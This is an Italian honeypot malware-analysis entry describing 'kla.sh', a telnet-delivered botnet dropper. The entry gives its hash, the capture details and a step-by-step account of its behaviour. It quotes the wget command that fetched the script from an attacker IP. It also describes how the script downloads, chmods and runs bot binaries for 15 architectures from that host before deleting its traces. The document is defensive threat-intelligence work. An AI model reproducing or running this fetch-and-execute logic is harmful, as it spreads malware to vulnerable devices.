# 12 — Telnet `kla.sh` 15-Arch Dropper (`85.121.148.131`)

## Sommario
- **File**: `kla.sh` (`3.274 B`, POSIX shell script con CRLF)
- **SHA-256**: `e822f5ecc9c6ca5e8bce8a3d97cfbddd65fe4ed05488e27f9390903163364524`
- **Cattura**: `2026-12-05T20:42:11.255Z` su honeypot `telnet` (`root`) da `213.193.244.210`
- **Comando**: `wget -O kla.sh http://85.121.148.131/bins/kla.sh`

## Comportamento
1. Tenta di spostarsi in `/tmp`, `/var/run`, `/mnt`, `/root` o `/`.
2. Esegue in sequenza `wget` e `curl -L` verso `http://85.121.148.131/bins/net.<arch>` salvando in `net_bot`, impostando `chmod 777 net_bot`, eseguendo `./net_bot net.<arch>` ed uscendo al primo successo.
3. **15 architetture target**: `x86_64`, `x86`, `mips`, `mpsl`, `arm`, `arm5`, `arm6`, `arm7`, `ppc`, `m68k`, `sh4`, `spc`, `arc`, `i686`, `i486`.
4. Al termine rimuove `net_bot` e `net_http.sh`.
